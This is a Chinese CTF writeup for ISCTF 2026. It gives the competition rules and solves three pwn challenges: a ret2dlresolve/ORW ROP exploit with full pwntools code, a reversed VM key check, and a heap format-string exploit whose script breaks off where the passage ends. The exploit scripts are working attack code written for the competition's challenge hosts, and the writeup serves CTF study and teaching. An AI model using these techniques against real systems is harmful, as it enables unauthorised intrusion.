# [个人团队] ISCTF2026的Writeup（probie）

> **2026年11月14日09:00 ~ 2026年11月20日17:00**
>
> **比赛地址：https://2026.isc.tf/#home**
>
> **复现地址：https://2026.isc.tf/#home**

> # 赛事规则
>
> 正式比赛时间**2026.11.14 09:00—2026.11.20 17:00**
>
> 北京时间
>
> [正式比赛入口↗](https://isctf2026.bluesharkinfo.com/)
>
> ## 参赛须知
>
> 每队最多 3 人
>
> ISCTF 2026 比赛规则 （2026-11-14 版） 一、总则 1. 本规则适用于 ISCTF 2026 全部参赛队伍，规定比赛期间的行为边界、提交要求与处置措施；报名、组队与资格审核以官方报名站为准。 2. 比赛时间：2026-11-14 09:00 至 2026-11-20 17:00（北京时间）。 3. 三条赛道（新生、进阶、社会）共用同一题库、Flag 判定与动态分值；开赛后默认锁定赛道与队伍成员。 4. 每队最多 3 人；一人一届只能在一个赛道有效报名。 二、账号与比赛环境 1. 使用报名时的用户名和密码登录比赛平台，账号仅限本人使用，不得共享或转借。 2. 动态题环境默认运行 2 小时，可续期 1 小时；停止、到期或答对后自动回收，端口与资源同时释放。 3. 环境仅供本队使用，不得访问、探测或干扰其他队伍的实例与端口。 4. 平台可能对异常高频请求采取限流或临时冻结，正常作答不受影响。 三、Flag 与提交 1. Flag 格式为 ISCTF{...}，以平台服务器判题结果为准。 2. 同一队伍同一题目只计一次分；动态题分值随有效解出队伍数下降，已解队伍的分值也会随之调整。 3. 禁止批量撞库式提交、自动化刷提交或任何形式的拒绝服务请求。 4. 平台判题失败时不会自动重试，请确认网络与实例状态后再提交。 四、Writeup 提交 1. 比赛结束后 5 小时内，即 2026-11-20 22:00 前提交；每支队伍共同提交一份，文件命名为“队伍名+赛道”，如“测试队伍_进阶赛道”。 2. Writeup 需包含解题思路、关键步骤截图、所用工具与脚本、Flag 获取过程，并能按文中步骤复现。 3. 未提交 Writeup 的队伍本次比赛成绩作废；漏交部分题目的，扣除该队伍在这些题目上获得的分值；内容不完整、无法复现或未按模板提交的，视情况扣分。 4. Writeup 模板将在比赛第一天发放，提交入口与注意事项以最后一天的公告为准。 五、禁止行为 P-01 攻击、扫描、渗透或干扰比赛平台、报名系统、评分系统及其基础设施。 P-02 攻击其他参赛队伍的主机、账号或通信。 P-03 攻击题目环境之外的任何互联网目标（非题目授权范围）。 P-04 共享或转借账号、代打、多队参赛、买卖 Flag 或答案。 P-05 跨队交换、传播题目 Flag 或解法以获取排名利益。 P-06 批量撞库式提交、自动化注册、拒绝服务类请求，包括对平台或题目入口的高频请求。 P-07 篡改或伪造提交记录、Writeup，冒充他人身份。 P-08 以未授权方式获取答案，包括读取他人容器、抓取平台数据库等。 P-09 违反法律法规的行为。 六、违规处理 1. 对严重破坏比赛公平、干扰赛事正常运行或攻击比赛平台的队伍，主办方有权视情节采取警告、扣分、取消题目或全场成绩、封禁账号或封禁队伍等措施。 2. 攻击平台或他人、共享账号、买卖 Flag 等严重行为，直接取消成绩并封禁。 3. 因平台限流或临时冻结被误伤的队伍，可通过官方公告渠道申诉。 七、AI 使用 1. 本比赛允许使用 AI，但不鼓励依赖 Agent 等自动化方式直接完成题目、追求奖项结果而忽视学习过程本身。我们更希望大家通过独立思考、友好交流和适度学习辅助，理解知识点、积累经验。 2. 无论是否使用 AI，选手须对提交内容负责：不得伪造解题过程，不得用 AI 生成规避平台监测的脚本，不得借 AI 实施第五章的禁止行为。 八、奖项设置 三条赛道分别评奖（单位：队）： 新生赛道：一等奖 1 队，二等奖 2 队，三等奖 3 队。 进阶赛道：一等奖 1 队，二等奖 2 队，三等奖 3 队。 社会赛道：一等奖 1 队，二等奖 1 队，三等奖 1 队。 奖品及具体安排以主办方后续公告为准。 九、其他 1. 比赛期间的重要通知以平台公告为准，请选手及时查看。 2. 本规则的最终解释权归 ISCTF 2026 主办方所有。



# Challenges



## Other



### 问卷调查

#### 题目介绍

> ...

---

#### 解题过程

```shell
提交成功，感谢你的真实反馈！
好评是鼓励，问题和建议也同样重要。
下方是「最后一题，听你说」的 Flag，请复制后返回比赛平台提交，获得 100 pt。
Flag：ISCTF{thanks_for_playing_see_you_next_time}
比赛还没有结束，祝你在最后一天继续有所收获！
```

---

#### 题目答案

##### Flag

```flag
ISCTF{thanks_for_playing_see_you_next_time}
```



## Pwn



### 偏移的路径

#### 题目介绍

> 你看见一条清晰的路线从起点通向终点，每一步都写在纸面上，逻辑严丝合缝。但当你真正踏上这条路，却会在某个转弯处突然失重——脚下的地面悄悄滑开，你被抛向一个从未标注过的方向。那个方向的入口不在任何地图上，只在“即将抵达终点”的那一瞬间才会敞开。你要做的，是在失重的那一秒里，把身体倾向你真正想去的地方。所有看上去的“终点”，不过是下一段旅程的伪装。

---

#### 解题过程

##### 1. pwn_patched

```shell
pwninit --bin pwn --libc ./libc* --ld ./ld*
```

```shell
linux-vdso.so.1 (0x00007fe431e99000)
libc.so.6 => ./libc.so.6 (0x00007fe431c00000)
./ld-linux-x86-64.so.2 => /lib64/ld-linux-x86-64.so.2 (0x00007fe431e9b000)
```

##### 2. 查看保护

```shell
checksec pwn_patched
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/偏移的路径/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- Linux64
- 无保护

```shell
seccomp-tools dump ./pwn_patched
```

```shell
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0003
 0002: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0003: 0x15 0x00 0x01 0x00000142  if (A != execveat) goto 0005
 0004: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0005: 0x15 0x00 0x01 0x00000009  if (A != mmap) goto 0007
 0006: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0007: 0x15 0x00 0x01 0x000000c3  if (A != llistxattr) goto 0009
 0008: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0009: 0x15 0x00 0x01 0x0000000f  if (A != rt_sigreturn) goto 0011
 0010: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0011: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

**分析**

- execve()

##### 3. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __int64 v4; // [rsp+0h] [rbp-50h] BYREF

  init(argc, argv, envp);
  if ( (unsigned int)init_sandbox() )
    return 1;
  do();
  return read(0, &v4, 0x49u);
}
```

**分析**

- 这个反编译不太准确，我们先看看汇编

##### 4. 查看汇编

```assembly
.text:00000000004012ED ; __int64 __fastcall init(_QWORD, _QWORD, _QWORD)
.text:00000000004012ED                 public init
.text:00000000004012ED init            proc near               ; CODE XREF: main+11↓p
.text:00000000004012ED ; __unwind {
.text:00000000004012ED                 endbr64
.text:00000000004012F1                 push    rbp
.text:00000000004012F2                 mov     rbp, rsp
.text:00000000004012F5                 mov     rax, cs:stdout@GLIBC_2_2_5
.text:00000000004012FC                 mov     esi, 0          ; buf
.text:0000000000401301                 mov     rdi, rax        ; stream
.text:0000000000401304                 call    _setbuf
.text:0000000000401309                 mov     rax, cs:stdin@GLIBC_2_2_5
.text:0000000000401310                 mov     esi, 0          ; buf
.text:0000000000401315                 mov     rdi, rax        ; stream
.text:0000000000401318                 call    _setbuf
.text:000000000040131D                 mov     rax, cs:stderr@GLIBC_2_2_5
.text:0000000000401324                 mov     esi, 0          ; buf
.text:0000000000401329                 mov     rdi, rax        ; stream
.text:000000000040132C                 call    _setbuf
.text:0000000000401331                 nop
.text:0000000000401332                 pop     rbp
.text:0000000000401333                 retn
.text:0000000000401333 ; } // starts at 4012ED
.text:0000000000401333 init            endp
.text:0000000000401333
.text:0000000000401334
.text:0000000000401334 ; =============== S U B R O U T I N E =======================================
.text:0000000000401334
.text:0000000000401334 ; Attributes: bp-based frame
.text:0000000000401334
.text:0000000000401334 ; int __fastcall main(int argc, const char **argv, const char **envp)
.text:0000000000401334                 public main
.text:0000000000401334 main            proc near               ; DATA XREF: _start+18↑o
.text:0000000000401334
.text:0000000000401334 ; FUNCTION CHUNK AT .text:00000000004013A6 SIZE 00000002 BYTES
.text:0000000000401334
.text:0000000000401334 ; __unwind {
.text:0000000000401334                 endbr64
.text:0000000000401338                 push    rbp
.text:0000000000401339                 mov     rbp, rsp
.text:000000000040133C                 sub     rsp, 50h
.text:0000000000401340                 mov     eax, 0
.text:0000000000401345                 call    init
.text:000000000040134A                 mov     eax, 0
.text:000000000040134F                 call    init_sandbox
.text:0000000000401354                 test    eax, eax
.text:0000000000401356                 jz      short loc_40135F
.text:0000000000401358                 mov     eax, 1
.text:000000000040135D                 jmp     short locret_4013A6
.text:000000000040135F ; ---------------------------------------------------------------------------
.text:000000000040135F
.text:000000000040135F loc_40135F:                             ; CODE XREF: main+22↑j
.text:000000000040135F                 call    do
.text:0000000000401364
.text:0000000000401364 go:                                     ; fd
.text:0000000000401364                 xor     edi, edi
.text:0000000000401366                 mov     rsi, rsp        ; buf
.text:0000000000401369                 xor     edx, edx
.text:000000000040136B                 mov     dl, 49h ; 'I'   ; nbytes
.text:000000000040136D                 call    _read
.text:0000000000401372                 retn
.text:0000000000401372 main            endp ; sp-analysis failed
.text:0000000000401372
.text:0000000000401373
.text:0000000000401373 ; =============== S U B R O U T I N E =======================================
.text:0000000000401373
.text:0000000000401373
.text:0000000000401373 ; void do()
.text:0000000000401373 do              proc near               ; CODE XREF: main:loc_40135F↑p
.text:0000000000401373                 pop     r15
.text:0000000000401375                 add     r15, 27h ; '''
.text:000000000040137C                 push    r15
.text:000000000040137E                 push    rbp
.text:000000000040137F                 mov     rbp, rsp
.text:0000000000401382                 sub     rsp, 8
.text:0000000000401386                 leave
.text:0000000000401387                 retn
.text:0000000000401387 do              endp
.text:0000000000401387
.text:0000000000401388 ; ---------------------------------------------------------------------------
.text:0000000000401388                 push    rbp
.text:0000000000401389                 push    rsp
.text:000000000040138A                 nop
.text:000000000040138B
.text:000000000040138B shellcode:
.text:000000000040138B                 lea     rax, [rbp-50h]
.text:000000000040138F                 mov     edx, 0A0h
.text:0000000000401394                 mov     rsi, rax
.text:0000000000401397                 mov     edi, 0
.text:000000000040139C                 call    _read
.text:00000000004013A1                 mov     eax, 0
.text:00000000004013A6 ; START OF FUNCTION CHUNK FOR main
.text:00000000004013A6
.text:00000000004013A6 locret_4013A6:                          ; CODE XREF: main+29↑j
.text:00000000004013A6                 leave
.text:00000000004013A7                 retn
.text:00000000004013A7 ; } // starts at 401334
.text:00000000004013A7 ; END OF FUNCTION CHUNK FOR main
```

**分析**

- IDA爆红了，存在类似花指令的问题
- go处read()无栈溢出，shellcode处read()栈溢出
- 这个花指令让我们不好看程序逻辑，而且这个花指令也不好解，所以我的想法是先用pwngdb调试一下，先了解一下程序的运行逻辑（热知识：花指令无法骗过CPU调试）

##### 5. GDB调试

```shell
gdb pwn_patched
```

```assembly
0x000000000040139c in main ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
───────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────────────────────────────────────
 RAX  0x7fffffffdc10 ◂— 0
 RBX  0
 RCX  0x7ffff7d26411 (prctl+81) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0xa0
*RDI  0
 RSI  0x7fffffffdc10 ◂— 0
 R8   0
 R9   0x7ffff7fc9040 ◂— endbr64 
 R10  0x7ffff7d26411 (prctl+81) ◂— cmp rax, -0x1000 /* 'H=' */
 R11  0x246
 R12  0x7fffffffdd78 —▸ 0x7fffffffe0fe ◂— 0x616b2f656d6f682f ('/home/ka')
 R13  0x401334 (main) ◂— endbr64 
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401140 (__do_global_dtors_aux) ◂— endbr64 
 R15  0x40138b (main+87) ◂— lea rax, [rbp - 0x50]
 RBP  0x7fffffffdc60 ◂— 1
 RSP  0x7fffffffdc10 ◂— 0
*RIP  0x40139c (main+104) ◂— call read@plt
────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────────────────────────
   0x401387 <main+83>     ret                                <main+87>
    ↓
   0x40138b <main+87>     lea    rax, [rbp - 0x50]     RAX => 0x7fffffffdc10 ◂— 0
   0x40138f <main+91>     mov    edx, 0xa0             EDX => 0xa0
   0x401394 <main+96>     mov    rsi, rax              RSI => 0x7fffffffdc10 ◂— 0
   0x401397 <main+99>     mov    edi, 0                EDI => 0
 ► 0x40139c <main+104>    call   read@plt                    <read@plt>
        fd: 0 (/dev/pts/0)
        buf: 0x7fffffffdc10 ◂— 0
        nbytes: 0xa0
 
   0x4013a1 <main+109>    mov    eax, 0                EAX => 0
   0x4013a6 <main+114>    leave  
   0x4013a7 <main+115>    ret    
 
   0x4013a8 <_fini>       endbr64 
   0x4013ac <_fini+4>     sub    rsp, 8
─────────────────────────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────────────────────────────────────
00:0000│ rax rsi rsp 0x7fffffffdc10 ◂— 0
... ↓                7 skipped
───────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────────────────────────────────────
 ► 0         0x40139c main+104
   1   0x7ffff7c29d90 None
   2   0x7ffff7c29e40 __libc_start_main+128
   3         0x4010b5 _start+37
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

**分析**

- 可以看到程序正常的逻辑是，先走init()，然后添加沙箱，然后走shellcode的read()栈溢出，最后exit(0)退出
- 我们的想法有很多，比如栈迁移，rop，ret2libc，jop，shellcode，syscall等
- 也有很多难点，比如buf是在stack上的，我们很难控制寄存器复用这个栈溢出
- 不过具体的做法还是取决于我们能拿到什么数据，先搜集一下数据先吧

##### 6. 数据搜集

IDA

- 无puts等输出函数可用
- 无backdoor等ond_gadget可用
- 无/bin/sh\x00可用
- 等等，很简洁，什么都没有

```assembly
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "pop" 
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop

[INFO] File: pwn
0x000000000040115d: pop rbp; ret; 
0x0000000000401176: pop rdi; ret; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "push"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: push

[INFO] File: pwn
0x000000000040137c: push r15; push rbp; mov rbp, rsp; sub rsp, 8; leave; ret; 
0x000000000040114d: push rbp; mov rbp, rsp; call 0x10d0; mov byte ptr [rip + 0x2f0b], 1; pop rbp; ret; 
0x000000000040137e: push rbp; mov rbp, rsp; sub rsp, 8; leave; ret; 
0x000000000040137d: push rdi; push rbp; mov rbp, rsp; sub rsp, 8; leave; ret; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "ret" 
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: ret

[INFO] File: pwn
0x00000000004012c6: ret 0x2be; 
0x0000000000401212: ret 0xc600; 
0x000000000040101a: ret; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "je" 
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: je

[INFO] File: pwn
0x0000000000401012: je 0x1016; call rax; 
0x0000000000401012: je 0x1016; call rax; add rsp, 8; ret; 
0x00000000004010db: je 0x10f0; mov eax, 0; test rax, rax; je 0x10f0; mov edi, 0x404040; jmp rax; 
0x00000000004010e5: je 0x10f0; mov edi, 0x404040; jmp rax; 
0x000000000040111d: je 0x1130; mov eax, 0; test rax, rax; je 0x1130; mov edi, 0x404040; jmp rax; 
0x0000000000401127: je 0x1130; mov edi, 0x404040; jmp rax; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "jmp"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: jmp

[INFO] File: pwn
0x00000000004010ec: jmp rax; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "leave; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: leave; ret;

[INFO] File: pwn
0x00000000004012eb: leave; ret; 

                                                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/偏移的路径]
└─$ ropper -f pwn --search "syscall"    
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: syscall
```

**分析**

- 可用的资源也很少，shellcode，ret2libc，syscall等都行不通了
- 于是想到了**ret2dlresolve**
- 我们可以先用ret2dlresolve泄露libc_base，然后用execve()执行**ORW**输出`flag`

##### 7. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("110.42.47.164", 28215)
# r = process(["./pwn_patched"])

elf = ELF("./pwn_patched")
libc = ELF("./libc.so.6")
rop = ROP([elf])

# gdb.attach(r, """
# b *0x40139c
# """)

pop_rdi_ret_elf_addr = rop.find_gadget(["pop rdi", "ret"])[0]

bss_elf_addr = 0x404040
my_bss_elf_addr = 0x404040 + 0xe10

stdout_got_elf_addr = 0x404040
plt_elf_addr = 0x401020

shellcode_elf_addr = 0x40138B
go_elf_addr = 0x401364
ret_elf_addr = 0x401387

payload = cyclic(0x50)
payload += p64(my_bss_elf_addr)
payload += p64(shellcode_elf_addr)
r.send(payload)

sleep(2)

dl = Ret2dlresolvePayload(elf, symbol="puts", args=[stdout_got_elf_addr], data_addr=my_bss_elf_addr - 0x50)

payload = dl.payload.ljust(0x50, b"\x00")
payload += p64(my_bss_elf_addr)
payload += p64(pop_rdi_ret_elf_addr) + p64(stdout_got_elf_addr) + p64(plt_elf_addr) + p64(dl.reloc_index)
payload += p64(go_elf_addr)
r.send(payload)

stdout_got_libc_addr = u64(r.recvn(6).ljust(8, b"\x00"))
libc_base_addr = stdout_got_libc_addr - 0x21b780

print("stdout_got_libc_addr", hex(stdout_got_libc_addr))
print("libc_base_addr", hex(libc_base_addr))

pop_rsi_libc_addr = libc_base_addr + 0x2be51
open_libc_addr = libc_base_addr + libc.sym["open"]
read_libc_addr = libc_base_addr + libc.sym["read"]
write_libc_addr = libc_base_addr + libc.sym["write"]

flag_buf_elf_addr = 0x404100

# open("/flag")
my_bss_elf_addr += 0x30
payload = p64(pop_rdi_ret_elf_addr) + p64(my_bss_elf_addr + 0x40) + p64(pop_rsi_libc_addr) + p64(0)
payload += p64(ret_elf_addr) + p64(open_libc_addr) + p64(go_elf_addr)
payload = payload.ljust(0x40, b"\x00") + b"/flag\x00".ljust(8, b"\x00")
r.send(payload.ljust(0x49, b"\x00"))

sleep(2)

# read(3, flag_buf, 0x49)
my_bss_elf_addr += 0x38
payload = p64(pop_rdi_ret_elf_addr) + p64(3) + p64(pop_rsi_libc_addr) + p64(flag_buf_elf_addr)
payload += p64(ret_elf_addr) + p64(read_libc_addr) + p64(go_elf_addr)
r.send(payload.ljust(0x49, b"\x00"))

sleep(2)

# write(1, flag_buf, 0x49)
my_bss_elf_addr += 0x38
payload = p64(pop_rdi_ret_elf_addr) + p64(1) + p64(pop_rsi_libc_addr) + p64(flag_buf_elf_addr)
payload += p64(ret_elf_addr) + p64(write_libc_addr) + p64(0)
r.send(payload.ljust(0x49, b"\x00"))

print(r.recvrepeat(3).decode().strip())

r.close()
```

```shell
stdout_got_libc_addr 0x7fe6dd21b780
libc_base_addr 0x7fe6dd000000
ISCTF{1ced7ca9cb03541b472f9ca2f6d45aef}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
ISCTF{1ced7ca9cb03541b472f9ca2f6d45aef}
```



### ez_pwn

#### 题目介绍

> `vmd` 是审计组为日志记录保留的导入器。记录里带着一个 16 字节的密钥，导入器只回答候选密钥是否被接受；密钥以 32 个十六进制字符传入。最后一条被接受的记录已经轮换下线，密钥随之丢失，请把它找回来。

---

#### 解题过程

##### 1. VM 结构

`malloc(0x1032c)`

- `+0x0000`：8 个 u32 寄存器 `r0..r7`
- `+0x0020`：64 KiB 内存
- `+0x10020`：256 字节操作码映射表
- `+0x10120`：IP
- `+0x10124`：比较标志
- `+0x10128`：输出缓冲区（512 字节）
- `+0x10328`：输出长度

操作码映射：body 中的 opcode 不是直接的 handler 编号，而是

```shell
handler = table[(fold ^ opcode) & 0xff]
fold = (seed ^ seed>>8 ^ seed>>16 ^ seed>>24) & 0xff   # 本题 seed=0x6d2e41a7 -> 0xa5
table  = vmd .rodata 0x4020a0 处的 256 字节
```

handler 共 23 个（0..0x16）：nop、`mov reg,reg/imm32`、`add/sub/xor/and reg,reg`、
`add reg,imm32`、`shl/shr`（立即数或寄存器）、`mul reg,imm8`、
`ld8/st8/ld32/st32`（地址取寄存器低 16 位并回绕）、`cmp`（等于则置标志）、
`je/jne/jmp`、`emit`（输出一个字节）、`halt`。

`main` 还会把解码后的 16 字节候选密钥拷到 VM 内存 `0xf000`，然后执行 body；
VM 输出的 7 字节就是 `ACCEPT\n` / `REJECT\n`。

##### 2. 检查程序

程序是自解密字节码：先在 `0xe000` 构造 S 盒并洗牌，再用它原地解密
`0x539` 起的 242 字节（解密后才是后续指令）。

关键阶段（VM 内存地址）：

1. **S 盒**（0x000-0x098）：`S[i]=i`，`i=255..1`，
   `r=(r*113+0x2b)&0xff`，`j=r^(i>>2)`，交换 `S[i],S[j]`。
2. **86 字节流**（0x09D-0x18D）：
   `r=(r*137+0x49+19*(i>>4)+31*(i&15))&0xff`，`stream[i]=r^S[(13i+7)&0xff]`，
   `r` 初值 `0x2b`。
3. **16 字节置换 P**（0x1BA-0x229）：`P=range(16)`，`r=0x37`，`i=15..1`，
   `r=(r*97+0x1d)&0xf`，`j=r^(i>>1)`，交换 `P[i],P[j]`。
   本题 `P = [10,9,8,5,1,4,0,3,12,14,15,13,2,11,6,7]`。
4. **检查流程**：把密钥经以下可逆变换，最后要求状态恰好等于 `stream[64:80]`：

```python
x = S[key]
x = P(x)              # x[i] = x[P[i]]
x ^= stream[0:16]
x = S(x); x = P(x)
x ^= stream[16:32]
x = S(x); x = P(x)
x ^= stream[32:48]
x ^= stream[48:64]
x = P(x); x = S(x)
x = rot128(x, stream[84])                       # 字节旋转 + 位旋转
for k in 0..3:  w_k = ROL32(33*w_k + stream[80+k], 11)   # w_k 为小端 u32
acc = stream[85]
for i in 0..15: acc = (acc + x[i] + 7*i) & 0xff; x[i] = acc
ACCEPT  <=>  x == stream[64:80]
```

`rot128` 按 VM 的实际实现：先做字节轮换
`t[(i+q)&15]=x[i]`（`q=stream[84]>>3`），再做位旋转
`out[i]=((t[i]<<s) + (t[(i+1)&15]>>(8-s))) & 0xff`（`s=stream[84]&7`）

##### 3. 求逆恢复密钥

以上每一步都是双射：XOR 自逆、S 盒/置换求逆、旋转取反、字混合
`w = (ROR32(w,11) - b) * 33^-1 mod 2^32`、累加和做差分。
从目标状态 `stream[64:80] = d29354f014c4dd3cb1d98b0c3449b6b1` 倒推即可：

```shell
key = 5ed9cadfbf6451258e98b68c981c170a
```

##### 4. 验证答案

```shell
./vmd 5ed9cadfbf6451258e98b68c981c170a session.vmb
```

```shell
ACCEPT
```

---

#### 题目答案

##### Flag

```flag
ISCTF{5ed9cadfbf6451258e98b68c981c170a}
```



### show_me

#### 题目介绍

> 一个菜单式 note 管理程序，提供添加、删除、查看笔记的功能。
> 请分析程序并获取 shell，读取 flag。

---

#### 解题过程

##### 1. pwn_patched

```shell
pwninit --bin pwn --libc ./libc* --ld ./ld*
```

```shell
linux-vdso.so.1 (0x00007ffa0d631000)
./libc.so.6 (0x00007ffa0d200000)
./ld-linux-x86-64.so.2 => /lib64/ld-linux-x86-64.so.2 (0x00007ffa0d633000)
```

##### 2. checksec

```shell
checksec pwn_patched
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/showme-attachment/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- Linux-amd64
- 保护全开

##### 3. ida

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  init(argc, argv, envp);
  while ( 1 )
  {
    print_logo();
    __isoc99_scanf("%d", &v3);
    if ( v3 == 4 )
      break;
    if ( v3 <= 4 )
    {
      switch ( v3 )
      {
        case 3:
          show();
          break;
        case 1:
          add();
          break;
        case 2:
          delete();
          break;
      }
    }
  }
  exit(0); // 直接 exit() 没有 ret
}
```

```c
unsigned __int64 show()
{
  _DWORD v1[2]; // [rsp+0h] [rbp-10h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  v1[0] = 0;
  v1[1] = 0;
  printf("> ");
  __isoc99_scanf("%d", v1);
  if ( !*((_QWORD *)&list + v1[0]) )
    exit(0);
  printf(*((const char **)&list + v1[0]));
  puts(&byte_2044);
  return v2 - __readfsqword(0x28u);
}
```

```c
unsigned __int64 add()
{
  unsigned int nbytes; // [rsp+0h] [rbp-10h] BYREF
  int nbytes_4; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  nbytes = 0;
  printf("> ");
  __isoc99_scanf("%d", &nbytes);
  for ( nbytes_4 = 0; *((_QWORD *)&list + nbytes_4); ++nbytes_4 )
    ;
  *((_QWORD *)&list + nbytes_4) = malloc((int)nbytes);
  if ( !*((_QWORD *)&list + nbytes_4) )
    exit(0);
  printf("> ");
  read(0, *((void **)&list + nbytes_4), nbytes);
  puts("OK!");
  return v3 - __readfsqword(0x28u);
}
```

```c
void *delete()
{
  int num; // [rsp+Ch] [rbp-4h]

  printf("> ");
  num = read_num();
  if ( !*((_QWORD *)&list + num) )
    exit(0);
  free(*((void **)&list + num));
  *((_QWORD *)&list + num) = 0;
  return &list;
}
```

**分析**

- `main`是一个循环菜单
- `show`中`printf(note)`的note是堆上用户数据，存在**堆上格式化字符串**
- `show/delete`的索引都无检查，**可越界**
- **非栈上fmt**慢慢构造2字节慢慢写

##### 4. exp

```python
import sys, time
from pwn import *

context.log_level = 'error'
context.binary = ELF('pwn', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

LIBC_RET = 0x29d90   # %13$p (__libc_start_call_main+0x80)
PIE_RET = 0x16e7     # %9$p (return address into main)
ADD_RSP8 = 0x1016    # add rsp, 8 ; ret
POP_RDI = 0x2a3e5
RET = 0x29139
BINSH = 0x1d8678
SYSTEM = 0x50d70

HOST, PORT = '110.42.47.164', 28223

def build_fmt(items):
    out, total = [], 0
    for val, spec in items:
        val &= 0xffff
        delta = (val - total) & 0xffff
        if delta:
            out.append('%%1$%dc' % delta)
        out.append('%' + spec)
        total = val
    return ''.join(out).encode()

class Exp:
    def __init__(self, p):
        self.p = p
        self.slot = 0
        p.recvuntil(b'> ', timeout=5)

    def add(self, data, size=None):
        p = self.p
        if size is None:
            size = max(len(data), 1)
        p.sendline(b'1')
        p.recvuntil(b'> ')
        p.sendline(str(size).encode())
        p.recvuntil(b'> ')
        p.send(data.ljust(size, b'\x00'))
        p.recvuntil(b'OK!')
        p.recvuntil(b'> ')
        s = self.slot
        self.slot += 1
        return s

    def show(self, idx, wait_menu=True):
        p = self.p
        p.sendline(b'3')
        p.recvuntil(b'> ')
        p.sendline(str(idx).encode())
        out = p.recvuntil(b'note != heap', timeout=8)
        if wait_menu:
            p.recvuntil(b'> ', timeout=8)
        return out.split(b'\n')[0]

    def fmt_call(self, fmt):
        return self.show(self.add(fmt))


def attempt(is_remote):
    p = remote(HOST, PORT) if is_remote else process(['./pwn'])
    try:
        x = Exp(p)
        v = x.fmt_call(b'%8$p|%9$p|%13$p|%17$p|%20$p|%34$p').split(b'|')
        R = int(v[0], 16)            # main's rbp / show's saved rbp
        pie_ret = int(v[1], 16)      # return address into main
        libc_ret = int(v[2], 16)     # return into __libc_start_call_main
        S0 = int(v[3], 16)           # &stack-slot holding env pointer #0
        S1 = int(v[5], 16)           # &stack-slot holding env pointer #1
        pie = pie_ret - PIE_RET
        libc_base = libc_ret - LIBC_RET
        m0 = 6 + (S0 - (R - 0x30)) // 8   # arg index whose value is [S0]
        m1 = 6 + (S1 - (R - 0x30)) // 8   # arg index whose value is [S1]
        v = x.fmt_call(('%%%d$p|%%%d$p' % (m0, m1)).encode()).split(b'|')
        E0 = int(v[0], 16)
        E1 = int(v[1], 16)
        log.info('R=%#x pie=%#x libc=%#x m0=%d m1=%d', R, pie, libc_base, m0, m1)

        if (E0 >> 16) != (R >> 16) or (E1 >> 16) != (R >> 16):
            p.close(); return None, 'page'
        if ((pie + ADD_RSP8) >> 16) != (pie_ret >> 16):
